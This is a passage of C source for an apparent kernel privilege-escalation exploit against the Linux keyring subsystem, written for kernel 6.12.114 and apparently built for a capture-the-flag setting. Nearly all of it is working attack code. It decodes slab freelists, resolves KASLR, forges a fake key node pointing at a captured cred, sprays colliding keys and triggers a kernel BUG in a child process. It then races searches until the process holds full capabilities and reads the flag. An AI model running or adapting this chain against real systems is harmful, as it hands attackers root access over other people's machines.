                          const char *filp_page_path, int search_cpu,
                          unsigned int timeout_ms)
{
    unsigned char payload_page[4096], filp_page[4096];
    unsigned char fake[H_DIRECT_FAKE_BYTES];
    uint64_t encoded[H_USER_PAYLOAD_OBJECTS_PER_SLAB];
    struct freelist_solution solution;
    struct keyring_kaslr_result kaslr;
    struct k2_target_choice choice = {0};
    struct k2_source_trigger source = {0};
    struct fake_spec fake_spec;
    struct head_fatal_arg fatal;
    key_serial_t carrier_ring, carriers[K2_KEPT_CARRIERS], dest;
    size_t carrier_count = 0;
    uint64_t cred, payload, fake_leaf;
    unsigned int cred_hits, i;
    pid_t fatal_pid;
    int rc;

    if (getenv("K2_SHORT_CHAIN"))
        return run_short_chain(payload_page_path, filp_page_path,
                               search_cpu, timeout_ms);
    (void)search_cpu;
    if (geteuid() == 0 || getuid() != 1000 || getegid() != 1000 ||
        getgid() != 1000)
        return -EPERM;
    rc = read_page_file(payload_page_path, payload_page);
    if (rc)
        return rc;
    extract_freelist_words(payload_page, encoded);
    rc = solve_freelist(encoded, &solution);
    if (rc)
        return rc;
    printf("HEAD_SLAB base=%#" PRIx64 " head=%d terminal=%d\n",
           solution.base, solution.head, solution.terminal);
    rc = k2_choose_head_leaf(&solution, &payload, &fake_leaf);
    if (rc) {
        printf("HEAD_LEAF_REJECT base=%#" PRIx64 " head=%d\n",
               solution.base, solution.head);
        return rc;
    }
    printf("HEAD_LEAF payload=%#" PRIx64 " fake=%#" PRIx64 "\n",
           payload, fake_leaf);

    rc = read_page_file(filp_page_path, filp_page);
    if (rc)
        return rc;
    rc = scan_filp_cred(filp_page, &cred, &cred_hits);
    if (rc)
        return rc;
    rc = keyring_kaslr_resolve("lts-6.12.114", 1, &kaslr);
    if (rc)
        return rc;
    rc = k2_select_target(kaslr.slide, fake_leaf, &choice);
    if (rc)
        return rc;
    fake_spec = (struct fake_spec){
        .cred = cred,
        .type = H_KEY_TYPE_USER_LINK + kaslr.slide,
        .domain_tag = H_DEFAULT_DOMAIN_TAG_LINK + kaslr.slide,
        .description = choice.target->link_address + kaslr.slide,
        .hash = choice.target_hash,
        .x = k2_index_x(choice.target),
    };
    build_direct_fake(fake, &fake_spec);
    put_u64(fake + K2_DIRECT_NODE_LEAF_OFFSET, fake_leaf);
    rc = validate_gadget_fake(fake);
    if (rc)
        return rc;

    rc = k2_runtime_take_payload_capture(&carrier_ring, carriers,
                                         ARRAY_SIZE(carriers),
                                         &carrier_count);
    if (rc)
        return rc;
    if (!carrier_count)
        return -ENOSPC;
    /* The captured page was decoded on the sample CPU; allocate from the same
     * CPU so the first carrier update takes the freelist head. */
    rc = pin_current_thread(1);
    if (rc)
        return rc;
    for (i = 0; i < carrier_count; i++) {
        rc = update_carrier(carriers[i], fake);
        if (rc)
            break;
    }
    printf("HEAD_FAKE_SPRAY carriers=%zu update_rc=%d\n", carrier_count, rc);
    if (rc)
        return rc;

    rc = k2_prepare_source(&choice.collision, fake_spec.type,
                           fake_spec.domain_tag, KEY_SPEC_PROCESS_KEYRING,
                           &source, NULL, 0, 0);
    if (rc)
        return rc;

    dest = create_keyring("head-dest", KEY_SPEC_PROCESS_KEYRING);
    if (dest < 0)
        return dest;
    if (keyctl_raw(KEYCTL_RESTRICT_KEYRING, (unsigned long)dest, 0, 0, 0) < 0)
        return -errno;

    fatal.ring = source.ring;
    memcpy(fatal.description, source.final_description,
           sizeof(fatal.description));
    fatal.description[sizeof(fatal.description) - 1] = 0;
    /* A BUG() on the fatal insertion kills the whole thread group, so run it
     * in a forked child.  The parent keeps the source ring alive and searches
     * the corrupted tree from its own process. */
    signal(SIGCHLD, SIG_IGN);
    fatal_pid = fork();
    if (fatal_pid < 0)
        return -errno;
    if (fatal_pid == 0) {
        printf("HEAD_FATAL_ADD ring=%d\n", fatal.ring);
        fflush(stdout);
        (void)add_key_raw("user", fatal.description, "x", 1, fatal.ring);
        printf("HEAD_FATAL_RETURN\n");
        fflush(stdout);
        _exit(0);
    }
    printf("HEAD_FATAL_CHILD pid=%ld\n", (long)fatal_pid);
    usleep(100000);

    {
        uint64_t deadline = monotonic_msec() + timeout_ms;

        while (monotonic_msec() < deadline) {
            long result;
            unsigned long long cap;

            errno = 0;
            result = keyctl_raw(KEYCTL_SEARCH, (unsigned long)source.ring,
                                (unsigned long)"user",
                                (unsigned long)choice.target->description,
                                (unsigned long)dest);
            if (result < 0) {
                int err = errno;

                cap = read_cap_eff();
                if ((cap & UINT64_C(0xffffffff)) ==
                    UINT64_C(0xffffffff)) {
                    int flag_rc = try_flag();

                    printf("HEAD_SEARCH_EFFECT result=%ld errno=%d "
                           "CapEff=%016llx flag_rc=%d\n",
                           result, err, cap, flag_rc);
                    return flag_rc;
                }
            }
            usleep(1000);
        }
    }
    printf("HEAD_SEARCH_TIMEOUT\n");
    return -ETIMEDOUT;
}

static int k2_support_call(int argc, char **argv, const char *stage);


struct k2_short_msg {
    key_serial_t ring;
    char final_description[K2_LONG_DESC_MAX];
};

static int run_short_chain(const char *payload_page_path,
                           const char *filp_page_path, int search_cpu,
                           unsigned int timeout_ms)
{
    unsigned char payload_page[4096], filp_page[4096];
    unsigned char fake[H_DIRECT_FAKE_BYTES];
    uint64_t encoded[H_USER_PAYLOAD_OBJECTS_PER_SLAB];
    struct freelist_solution solution;
    struct keyring_kaslr_result kaslr;
    struct k2_target_choice choice = {0};
    struct k2_collision_class short_class;
    struct fake_spec fake_spec;
    struct k2_short_msg msg;
    key_serial_t carrier_ring, carriers[K2_KEPT_CARRIERS], spray_ring, dest;
    key_serial_t spray[96];
    unsigned int spray_count = 0;
    size_t carrier_count = 0;
    uint64_t cred, payload, fake_leaf;
    unsigned int cred_hits, i;
    int go_pipe[2] = {-1, -1}, msg_pipe[2] = {-1, -1};
    pid_t child;
    int rc, status = 0;

    (void)search_cpu;
    if (geteuid() == 0 || getuid() != 1000 || getegid() != 1000 ||
        getgid() != 1000)
        return -EPERM;
    rc = read_page_file(payload_page_path, payload_page);
    if (rc)
        return rc;
    extract_freelist_words(payload_page, encoded);
    rc = solve_freelist(encoded, &solution);
    if (rc)
        return rc;
    rc = k2_choose_head_leaf(&solution, &payload, &fake_leaf);
    if (rc)
        return rc;
    rc = read_page_file(filp_page_path, filp_page);
    if (rc)
        return rc;
    rc = scan_filp_cred(filp_page, &cred, &cred_hits);
    if (rc)
        return rc;
    rc = keyring_kaslr_resolve("lts-6.12.114", 1, &kaslr);
    if (rc)
        return rc;
    rc = k2_select_target(kaslr.slide, fake_leaf, &choice);
    if (rc)
        return rc;
    rc = k2_build_short_class(H_KEY_TYPE_USER_LINK + kaslr.slide,
                              H_DEFAULT_DOMAIN_TAG_LINK + kaslr.slide,
                              (unsigned int)(choice.target_hash & 0xffU),
                              &short_class);
    if (rc) {
        printf("SHORT_CLASS_FAIL rc=%d low=%#x\\n", rc,
               (unsigned int)(choice.target_hash & 0xffU));
        return rc;
    }
    choice.collision = short_class;
    fake_spec = (struct fake_spec){
        .cred = cred,
        .type = H_KEY_TYPE_USER_LINK + kaslr.slide,
        .domain_tag = H_DEFAULT_DOMAIN_TAG_LINK + kaslr.slide,
        .description = choice.target->link_address + kaslr.slide,
        .hash = choice.target_hash,
        .x = k2_index_x(choice.target),
    };
    build_direct_fake(fake, &fake_spec);
    put_u64(fake + K2_DIRECT_NODE_LEAF_OFFSET, fake_leaf);
    rc = validate_gadget_fake(fake);
    if (rc)
        return rc;
    printf("SHORT_READY cred=%#" PRIx64 " payload=%#" PRIx64
           " fake=%#" PRIx64 " target=%u low=%#x\\n",
           cred, payload, fake_leaf, choice.target_index,
           (unsigned int)(choice.target_hash & 0xffU));

    rc = k2_runtime_take_payload_capture(&carrier_ring, carriers,
                                         ARRAY_SIZE(carriers),
                                         &carrier_count);
    if (rc)
        return rc;
    if (!carrier_count)
        return -ENOSPC;
    rc = pin_current_thread(1);
    if (rc)
        return rc;
    for (i = 0; i < carrier_count; i++) {
        rc = update_carrier(carriers[i], fake);
        if (rc)
            return rc;
    }

    if (pipe2(go_pipe, O_CLOEXEC) < 0 || pipe2(msg_pipe, O_CLOEXEC) < 0)
        return -errno;
    child = fork();
    if (child < 0)
        return -errno;
    if (child == 0) {
        key_serial_t ring, serial = 0, outlier_serial = 0;
        char ring_desc[64];
        char outlier[32];
        long value;

        close(go_pipe[1]);
        close(msg_pipe[0]);
        snprintf(ring_desc, sizeof(ring_desc), "k2-short-%ld",
                 (long)getpid());
        value = add_key_raw("keyring", ring_desc, NULL, 0,
                            KEY_SPEC_PROCESS_KEYRING);
        if (value < 0)
            _exit(210);
        ring = (key_serial_t)value;
        for (i = 0; i < 16; i++) {
            if (k2_add_user_description(
                    ring, short_class.descriptions[i], &serial) != 0)
                _exit(211);
        }
        snprintf(outlier, sizeof(outlier), "q%05x",
                 short_class.descriptions_outlier);
        if (k2_add_user_description(ring, outlier, &outlier_serial) != 0)
            _exit(212);
        value = keyctl_raw(KEYCTL_UNLINK, (unsigned long)outlier_serial,
                           (unsigned long)ring, 0, 0);
        if (value < 0)
            _exit(213);
        if (keyctl_raw(KEYCTL_SETPERM, (unsigned long)ring,
                       UINT32_C(0x3f3f0000), 0, 0) < 0)
            _exit(214);
        msg.ring = ring;
        memcpy(msg.final_description, short_class.descriptions[16],
               short_class.length + 1);
        if (k2_fd_write_all(msg_pipe[1], &msg, sizeof(msg)) != 0)
            _exit(215);
        close(msg_pipe[1]);
        {
            char go;
            if (read(go_pipe[0], &go, 1) != 1)
                _exit(216);
        }
        close(go_pipe[0]);
        (void)add_key_raw("user", msg.final_description, "x", 1, ring);
        _exit(0);
    }

    close(go_pipe[0]);
    go_pipe[0] = -1;
    close(msg_pipe[1]);
    msg_pipe[1] = -1;
    rc = k2_fd_read_all(msg_pipe[0], &msg, sizeof(msg));
    close(msg_pipe[0]);
    msg_pipe[0] = -1;
    if (rc)
        return rc;

    spray_ring = create_keyring("short-spray", KEY_SPEC_PROCESS_KEYRING);
    if (spray_ring < 0)
        return spray_ring;
    for (i = 0; i < ARRAY_SIZE(spray); i++) {
        char desc[32];
        long ret;

        snprintf(desc, sizeof(desc), "s%05u", i);
        ret = add_key_raw("user", desc, &fake_leaf, sizeof(fake_leaf),
                          spray_ring);
        if (ret < 0)
            break;
        spray[spray_count++] = (key_serial_t)ret;
    }
    printf("SHORT_SPRAY count=%u\\n", spray_count);
    if (spray_count < 8)
        return -ENOSPC;
    /* The final add allocates its own 32-byte user payload first, then the
     * shortcut.  Free two holes; each hole's +32 neighbour is a live spray
     * payload whose data (offset 24) is fake_leaf. */
    (void)keyctl_raw(KEYCTL_REVOKE, (unsigned long)spray[spray_count / 4], 0,
                     0, 0);
    (void)keyctl_raw(KEYCTL_REVOKE, (unsigned long)spray[spray_count / 2], 0,
                     0, 0);
    if (k2_fd_write_all(go_pipe[1], "g", 1) != 0)
        return -EPIPE;
    close(go_pipe[1]);
    go_pipe[1] = -1;
    if (waitpid(child, &status, 0) < 0)
        return -errno;
    printf("SHORT_FATAL_STATUS signaled=%d sig=%d exit=%d\\n",
           WIFSIGNALED(status), WIFSIGNALED(status) ? WTERMSIG(status) : 0,
           WIFEXITED(status) ? WEXITSTATUS(status) : -1);

    dest = create_keyring("short-dest", KEY_SPEC_PROCESS_KEYRING);
    if (dest < 0)
        return dest;
    if (keyctl_raw(KEYCTL_RESTRICT_KEYRING, (unsigned long)dest, 0, 0, 0) < 0)
        return -errno;
    {
        uint64_t deadline = monotonic_msec() + timeout_ms;

        while (monotonic_msec() < deadline) {
            long result;
            unsigned long long cap;

            errno = 0;
            result = keyctl_raw(KEYCTL_SEARCH, (unsigned long)msg.ring,
                                (unsigned long)"user",
                                (unsigned long)choice.target->description,
                                (unsigned long)dest);
            if (result < 0) {
                int err = errno;

                cap = read_cap_eff();
                if ((cap & UINT64_C(0xffffffff)) ==
                    UINT64_C(0xffffffff)) {
                    int flag_rc = try_flag();

                    printf("SHORT_SEARCH_EFFECT result=%ld errno=%d "
                           "CapEff=%016llx flag_rc=%d\\n",
                           result, err, cap, flag_rc);
                    return flag_rc;
                }
            }
            usleep(1000);
        }
    }
    printf("SHORT_SEARCH_TIMEOUT\\n");
    return -ETIMEDOUT;
}

static int run_head_full(int search_cpu, unsigned int timeout_ms)
{
    unsigned int public_attempts = 512, payload_attempts = 4096;
    unsigned int reserve_mib = 256, cred_files = 1800, cred_attempts = 512;
    char prefix[96], control_path[128], cred_control_path[128];
    char payload_path[128], filp_path[128];
    char public_text[16], payload_text[16], reserve_text[16];
    char cred_files_text[16], cred_attempts_text[16];
    char *public_argv[5], *payload_argv[6], *cred_control_argv[5];
    char *cred_pressure_argv[7];
    long process_ring;
    unsigned long long initial_cap_eff;
    int rc;

    if (getuid() != 1000 || geteuid() != 1000 || getgid() != 1000 ||
        getegid() != 1000)
        return -EPERM;
    rc = read_cap_eff_checked(&initial_cap_eff);
    if (rc)
        return rc;
    if (initial_cap_eff != 0)
        return -EPERM;
    if (try_flag() != -EACCES)
        return -EACCES;
    process_ring = keyctl_raw(KEYCTL_GET_KEYRING_ID,
                              (unsigned long)KEY_SPEC_PROCESS_KEYRING, 1, 0, 0);
    if (process_ring < 0)
        return -errno;
    snprintf(prefix, sizeof(prefix), "/tmp/k2-head-%ld", (long)getpid());
    snprintf(control_path, sizeof(control_path), "%s-control.bin", prefix);
    snprintf(cred_control_path, sizeof(cred_control_path),
             "%s-cred-control.bin", prefix);
    snprintf(payload_path, sizeof(payload_path), "%s-payload.bin", prefix);
    snprintf(filp_path, sizeof(filp_path), "%s-filp.bin", prefix);
    snprintf(public_text, sizeof(public_text), "%u", public_attempts);
    snprintf(payload_text, sizeof(payload_text), "%u", payload_attempts);
    snprintf(reserve_text, sizeof(reserve_text), "%u", reserve_mib);
    snprintf(cred_files_text, sizeof(cred_files_text), "%u", cred_files);
    snprintf(cred_attempts_text, sizeof(cred_attempts_text), "%u",
             cred_attempts);

    public_argv[0] = "k2_runtime_support";
    public_argv[1] = "--public-user-control";
    public_argv[2] = control_path;
    public_argv[3] = public_text;
    public_argv[4] = NULL;
    rc = k2_support_call(4, public_argv, "public_control");
    if (rc)
        goto out;
    payload_argv[0] = "k2_runtime_support";
    payload_argv[1] = "--capture-payload-pressure-keep";
    payload_argv[2] = payload_path;
    payload_argv[3] = payload_text;
    payload_argv[4] = reserve_text;
    payload_argv[5] = NULL;
    rc = k2_support_call(5, payload_argv, "payload_capture");
    if (rc)
        goto out;
    cred_control_argv[0] = "k2_runtime_support";
    cred_control_argv[1] = "--public-user-cred-control";
    cred_control_argv[2] = cred_control_path;
    cred_control_argv[3] = public_text;
    cred_control_argv[4] = NULL;
    rc = k2_support_call(4, cred_control_argv, "cred_control");
    if (rc)
        goto out;
    cred_pressure_argv[0] = "k2_runtime_support";
    cred_pressure_argv[1] = "--capture-cred-pressure";
    cred_pressure_argv[2] = filp_path;
    cred_pressure_argv[3] = cred_files_text;
    cred_pressure_argv[4] = cred_attempts_text;
    cred_pressure_argv[5] = reserve_text;
    cred_pressure_argv[6] = NULL;
    rc = k2_support_call(6, cred_pressure_argv, "cred_capture_pressure");
    if (rc)
        goto out;
    rc = run_head_chain(payload_path, filp_path, search_cpu, timeout_ms);
out:
    unlink(control_path);
    unlink(cred_control_path);
    unlink(payload_path);
    unlink(filp_path);
    return rc;
}

static int k2_build_short_class(uint64_t type, uint64_t domain,
                                unsigned int low_byte,
                                struct k2_collision_class *result)
{
    static uint32_t counters[256][K2_COLLISION_KEYS];
    static unsigned short counts[256];
    unsigned int other;
    char description[8];

    memset(counters, 0, sizeof(counters));
    memset(counts, 0, sizeof(counts));
    for (uint32_t counter = 0; counter < K2_SHORT_SEARCH_MAX; counter++) {
        unsigned int bucket;
        int len = snprintf(description, sizeof(description), "q%05x",
                           counter);
        uint64_t h;

        if (len != 6)
            return -EIO;
        h = k2_key_hash(type, domain, (const unsigned char *)description,
                        (size_t)len, false);
        bucket = (unsigned int)(h & 0xffU);
        if (counts[bucket] < K2_COLLISION_KEYS)
            counters[bucket][counts[bucket]++] = counter;
    }
    if (counts[low_byte] < K2_COLLISION_KEYS)
        return -ENOENT;
    for (other = low_byte & 0xfU; other < 256; other += 16) {
        if (other != low_byte && counts[other])
            break;
    }
    if (other >= 256)
        return -ENOENT;
    memset(result, 0, sizeof(*result));
    result->length = 6;
    result->hash = k2_key_hash(type, domain,
                               (const unsigned char *)"q00000", 6, false);
    result->fake_slot = 0;
    for (unsigned int i = 0; i < K2_COLLISION_KEYS; i++) {
        snprintf((char *)result->descriptions[i],
                 sizeof(result->descriptions[i]), "q%05x",
                 counters[low_byte][i]);
    }
    result->descriptions_outlier = counters[other][0];
    result->short_class = true;
    return 0;
}

static int run_shape_test(void)
{
    struct k2_target_choice choice = {0};
    uint64_t fake_leaf = UINT64_C(0xffff8880e50db018);
    char outlier[32] = {0};
    pid_t pid;
    int status = 0, rc;

    rc = k2_select_target(0, fake_leaf, &choice);
    if (rc) {
        printf("SHAPE_SELECT_FAIL rc=%d\n", rc);
        return 1;
    }
    if (getenv("K2_SHAPE_LOWBYTE")) {
        unsigned int low = (unsigned int)strtoul(
            getenv("K2_SHAPE_LOWBYTE"), NULL, 0) & 0xffU;
        rc = k2_build_short_class(H_KEY_TYPE_USER_LINK,
                                  H_DEFAULT_DOMAIN_TAG_LINK, low,
                                  &choice.collision);
        printf("SHAPE_LOWBYTE low=%#x rc=%d\n", low, rc);
        if (rc)
            return 1;
    }
    if (choice.collision.short_class)
        snprintf(outlier, sizeof(outlier), "q%05x",
                 choice.collision.descriptions_outlier);
    printf("SHAPE class_hash=%#018" PRIx64 " target_hash=%#018" PRIx64
           " desc_len=%zu target_index=%u outlier=%s\n",
           choice.collision.hash, choice.target_hash, choice.collision.length,
           choice.target_index, outlier[0] ? outlier : "-");
    fflush(stdout);
    signal(SIGCHLD, SIG_DFL);
    pid = fork();
    if (pid < 0)
        return 1;
    if (pid == 0) {
        key_serial_t ring, serial = 0, outlier_serial = 0;
        char ring_desc[64];
        long value;
        unsigned int i;

        snprintf(ring_desc, sizeof(ring_desc), "k2-shape-%ld", (long)getpid());
        value = add_key_raw("keyring", ring_desc, NULL, 0,
                            KEY_SPEC_PROCESS_KEYRING);
        if (value < 0)
            _exit(200);
        ring = (key_serial_t)value;
        for (i = 0; i < 16; i++) {
            if (k2_add_user_description(ring,
                                        choice.collision.descriptions[i],
                                        &serial) != 0)
                _exit(201);
        }
        if (choice.collision.short_class) {
            if (k2_add_user_description(ring, outlier, &outlier_serial) != 0)
                _exit(202);
        } else {
            if (k2_add_user_description(
                    ring, choice.collision.descriptions[16],
                    &outlier_serial) != 0)
                _exit(202);
        }
        value = keyctl_raw(KEYCTL_UNLINK, (unsigned long)outlier_serial,
                           (unsigned long)ring, 0, 0);
        if (value < 0)
            _exit(203);
        value = add_key_raw("user", choice.collision.descriptions[16],
                            "x", 1, ring);
        if (value < 0)
            _exit(204);
        _exit(0);
    }
    if (waitpid(pid, &status, 0) < 0)
        return 1;
    if (WIFSIGNALED(status)) {
        printf("SHAPE_BUG signal=%d\n", WTERMSIG(status));
        return 0;
    }
    printf("SHAPE_NO_BUG exit=%d\n", WEXITSTATUS(status));
    return 1;
}

static int run_vuln_shape_test(void)
{
    uint32_t same[K2_COLLISION_KEYS], outlier;
    key_serial_t ring, serial = 0, outlier_serial = 0;
    char ring_desc[64];
    pid_t pid;
    int status = 0, rc;

    rc = k2_find_short_shape(H_KEY_TYPE_USER_LINK,
                             H_DEFAULT_DOMAIN_TAG_LINK, same, &outlier);
    if (rc) {
        printf("VSHAPE_FIND_FAIL rc=%d\n", rc);
        return 1;
    }
    printf("VSHAPE same0=%u same16=%u outlier=%u\n",
           same[0], same[16], outlier);
    fflush(stdout);
    signal(SIGCHLD, SIG_DFL);
    pid = fork();
    if (pid < 0)
        return 1;
    if (pid == 0) {
        snprintf(ring_desc, sizeof(ring_desc), "k2-vshape-%ld",
                 (long)getpid());
        long value = add_key_raw("keyring", ring_desc, NULL, 0,
                                 KEY_SPEC_PROCESS_KEYRING);
        if (value < 0)
            _exit(2);
        ring = (key_serial_t)value;
        for (unsigned int i = 0; i < 16; i++) {
            if (k2_add_short_key(ring, same[i], &serial) != 0)
                _exit(3);
        }
        if (k2_add_short_key(ring, outlier, &outlier_serial) != 0)
            _exit(4);
        value = keyctl_raw(KEYCTL_UNLINK, (unsigned long)outlier_serial,
                           (unsigned long)ring, 0, 0);
        if (value < 0)
            _exit(5);
        (void)k2_add_short_key(ring, same[16], &serial);
        _exit(0);
    }
    if (waitpid(pid, &status, 0) < 0)
        return 1;
    if (WIFSIGNALED(status)) {
        printf("VSHAPE_BUG signal=%d\n", WTERMSIG(status));
        return 0;
    }
    printf("VSHAPE_NO_BUG exit=%d\n", WEXITSTATUS(status));
    return 1;
}

static int run_shape_search(void)
{
    struct k2_target_choice choice = {0};
    uint64_t fake_leaf = UINT64_C(0xffff8880e50db018);
    unsigned int o, f;
    int rc;

    rc = k2_select_target(0, fake_leaf, &choice);
    if (rc) {
        printf("SHAPE_SEARCH_SELECT_FAIL rc=%d\n", rc);
        return 1;
    }
    printf("SHAPE_SEARCH target_hash=%#018" PRIx64 " collisions=%u "
           "desc_len=%zu target_index=%u\n",
           choice.target_hash, K2_COLLISION_KEYS, choice.collision.length,
           choice.target_index);
    fflush(stdout);
    signal(SIGCHLD, SIG_DFL);
    for (o = 0; o < K2_COLLISION_KEYS; o++) {
        for (f = 0; f < K2_COLLISION_KEYS; f++) {
            pid_t pid;
            int status = 0;

            if (o == f)
                continue;
            pid = fork();
            if (pid < 0)
                return 1;
            if (pid == 0) {
                key_serial_t ring, serial = 0, outlier_serial = 0;
                char ring_desc[64];
                unsigned int i;
                long value;

                snprintf(ring_desc, sizeof(ring_desc), "k2-shape-%ld-%u-%u",
                         (long)getpid(), o, f);
                value = add_key_raw("keyring", ring_desc, NULL, 0,
                                    KEY_SPEC_PROCESS_KEYRING);
                if (value < 0)
                    _exit(2);
                ring = (key_serial_t)value;
                for (i = 0; i < K2_COLLISION_KEYS; i++) {
                    if (i == o || i == f)
                        continue;
                    if (k2_add_user_description(
                            ring, choice.collision.descriptions[i],
                            &serial) != 0)
                        _exit(3);
                }
                if (k2_add_user_description(
                        ring, choice.collision.descriptions[o],
                        &outlier_serial) != 0)
                    _exit(4);
                value = keyctl_raw(KEYCTL_UNLINK,
                                   (unsigned long)outlier_serial,
                                   (unsigned long)ring, 0, 0);
                if (value < 0)
                    _exit(5);
                (void)add_key_raw("user",
                                  choice.collision.descriptions[f], "x", 1,
                                  ring);
                _exit(0);
            }
            if (waitpid(pid, &status, 0) < 0)
                return 1;
            if (WIFSIGNALED(status)) {
                printf("SHAPE_SEARCH_FOUND outlier=%u final=%u signal=%d\n",
                       o, f, WTERMSIG(status));
                fflush(stdout);
                return 0;
            }
        }
    }
    printf("SHAPE_SEARCH_NONE\n");
    return 1;
}

static int k2_env_uint(const char *name, unsigned int default_value,
                       unsigned int minimum, unsigned int maximum,
                       unsigned int *result)
{
    const char *text = getenv(name);
    char *end;
    unsigned long value;

    if (!text || !*text) {
        *result = default_value;
        return 0;
    }
    errno = 0;
    value = strtoul(text, &end, 0);
    if (errno || *end || value < minimum || value > maximum)
        return -EINVAL;
    *result = (unsigned int)value;
    return 0;
}

static int k2_support_call(int argc, char **argv, const char *stage)
{
    int result = k2_runtime_support_dispatch(argc, argv);

    printf("FULL_CHAIN_SUPPORT stage=%s dispatch_result=%d\n", stage,
           result);
    return result == 0 ? 0 : -ENODATA;
}

static int run_full_chain(int search_cpu, unsigned int timeout_ms,
                          size_t spray_count)
{
    unsigned int public_attempts, payload_attempts, reserve_mib;
    unsigned int cred_control_attempts, cred_files, cred_attempts;
    unsigned int cred_pressure_fallback;
    char prefix[96], control_path[128], cred_control_path[128];
    char payload_path[128], filp_path[128];
    char public_text[16], payload_text[16], reserve_text[16];
    char cred_control_text[16], cred_files_text[16], cred_attempts_text[16];
    char *public_argv[5], *payload_argv[6], *cred_control_argv[5];
    char *cred_argv[6], *cred_pressure_argv[7];
    long process_ring;
    unsigned long long initial_cap_eff;
    int rc, denied_control;

    rc = arm_release_watchdog();
    if (rc)
        return rc;
    if (getuid() != 1000 || geteuid() != 1000 ||
        getgid() != 1000 || getegid() != 1000)
        return -EPERM;
    rc = read_cap_eff_checked(&initial_cap_eff);
    if (rc)
        return rc;
    if (initial_cap_eff != 0)
        return -EPERM;
    printf("FULL_CHAIN_IDENTITY uid=%ld euid=%ld gid=%ld egid=%ld "
           "CapEff=%016llx watchdog_seconds=%u\n",
           (long)getuid(), (long)geteuid(), (long)getgid(), (long)getegid(),
           initial_cap_eff, K2_RELEASE_WATCHDOG_SECONDS);
    if (k2_env_uint("K2_PUBLIC_ATTEMPTS", 512, 1, 16384,
                    &public_attempts) ||
        k2_env_uint("K2_PAYLOAD_ATTEMPTS", 4096, 1, 16384,
                    &payload_attempts) ||
        k2_env_uint("K2_RESERVE_MIB", 256, 64, 4096, &reserve_mib) ||
        k2_env_uint("K2_CRED_CONTROL_ATTEMPTS", 512, 1, 16384,
                    &cred_control_attempts) ||
        k2_env_uint("K2_CRED_FILES", 1800, H_FILES_PER_ORDER0_SLAB, 4096,
                    &cred_files) ||
        k2_env_uint("K2_CRED_ATTEMPTS", 512, 1, 16384,
                    &cred_attempts) ||
        k2_env_uint("K2_CRED_PRESSURE_FALLBACK", 1, 0, 1,
                    &cred_pressure_fallback))
        return -EINVAL;
    snprintf(prefix, sizeof(prefix), "/tmp/k2-full-%ld", (long)getpid());
    snprintf(control_path, sizeof(control_path), "%s-control.bin", prefix);
    snprintf(cred_control_path, sizeof(cred_control_path),
             "%s-cred-control.bin", prefix);
    snprintf(payload_path, sizeof(payload_path), "%s-payload.bin", prefix);
    snprintf(filp_path, sizeof(filp_path), "%s-filp.bin", prefix);
    snprintf(public_text, sizeof(public_text), "%u", public_attempts);
    snprintf(payload_text, sizeof(payload_text), "%u", payload_attempts);
    snprintf(reserve_text, sizeof(reserve_text), "%u", reserve_mib);
    snprintf(cred_control_text, sizeof(cred_control_text), "%u",
             cred_control_attempts);
    snprintf(cred_files_text, sizeof(cred_files_text), "%u", cred_files);
    snprintf(cred_attempts_text, sizeof(cred_attempts_text), "%u",
             cred_attempts);
    printf("FULL_CHAIN_CONFIG public_attempts=%u payload_attempts=%u "
           "reserve_mib=%u cred_control_attempts=%u cred_files=%u "
           "cred_attempts=%u cred_pressure_fallback=%u search_cpu=%d "
           "timeout_ms=%u spray_count=%zu\n",
           public_attempts, payload_attempts, reserve_mib,
           cred_control_attempts, cred_files, cred_attempts,
           cred_pressure_fallback, search_cpu, timeout_ms, spray_count);

    denied_control = try_flag();
    printf("FULL_CHAIN_FLAG_CONTROL rc=%d expected_errno=%d\n",
           denied_control, EACCES);
    if (denied_control != -EACCES) {
        rc = denied_control == 0 ? -EALREADY : denied_control;
        goto out;
    }

    /* Installing the first process keyring performs prepare_creds() and
     * commit_creds().  Do it before the filp oracle so the captured f_cred is
     * the stable pointer shared by every later search/refill thread. */
    process_ring = keyctl_raw(KEYCTL_GET_KEYRING_ID,
                              (unsigned long)KEY_SPEC_PROCESS_KEYRING,
                              1, 0, 0);
    if (process_ring < 0) {
        rc = -errno;
        goto out;
    }
    printf("FULL_CHAIN_PROCESS_KEYRING_READY serial=%ld\n", process_ring);

    public_argv[0] = "k2_runtime_support";
    public_argv[1] = "--public-user-control";
    public_argv[2] = control_path;
    public_argv[3] = public_text;
    public_argv[4] = NULL;
    puts("FULL_CHAIN_STAGE gate0_public_user_geometry_control");
    rc = k2_support_call(4, public_argv, "public_control");
    if (rc)
        goto out;

    payload_argv[0] = "k2_runtime_support";
    payload_argv[1] = "--capture-payload-pressure-keep";
    payload_argv[2] = payload_path;
    payload_argv[3] = payload_text;
    payload_argv[4] = reserve_text;
    payload_argv[5] = NULL;
    puts("FULL_CHAIN_STAGE gate1a_quarantined_pressure_payload_capture");
    rc = k2_support_call(5, payload_argv, "payload_capture");
    if (rc)
        goto out;

    cred_control_argv[0] = "k2_runtime_support";
    cred_control_argv[1] = "--public-user-cred-control";
    cred_control_argv[2] = cred_control_path;
    cred_control_argv[3] = cred_control_text;
    cred_control_argv[4] = NULL;
    puts("FULL_CHAIN_STAGE filp_geometry_control");
    rc = k2_support_call(4, cred_control_argv, "cred_control");
    if (rc)
        goto out;

    if (cred_pressure_fallback) {
        cred_pressure_argv[0] = "k2_runtime_support";
        cred_pressure_argv[1] = "--capture-cred-pressure";
        cred_pressure_argv[2] = filp_path;
        cred_pressure_argv[3] = cred_files_text;
        cred_pressure_argv[4] = cred_attempts_text;
        cred_pressure_argv[5] = reserve_text;
        cred_pressure_argv[6] = NULL;
        puts("FULL_CHAIN_STAGE presplice_filp_cred_pressure_capture");
        rc = k2_support_call(6, cred_pressure_argv,
                             "cred_capture_pressure");
    } else {
        cred_argv[0] = "k2_runtime_support";
        cred_argv[1] = "--capture-cred";
        cred_argv[2] = filp_path;
        cred_argv[3] = cred_files_text;
        cred_argv[4] = cred_attempts_text;
        cred_argv[5] = NULL;
        puts("FULL_CHAIN_STAGE presplice_filp_cred_capture");
        rc = k2_support_call(5, cred_argv, "cred_capture");
    }
    if (rc)
        goto out;

    puts("FULL_CHAIN_STAGE decode_reback_collision_race_trigger");
    rc = run_integrated_chain(payload_path, filp_path, search_cpu,
                              timeout_ms, spray_count);
out:
    unlink(control_path);
    unlink(cred_control_path);
    unlink(payload_path);
    unlink(filp_path);
    return rc;
}

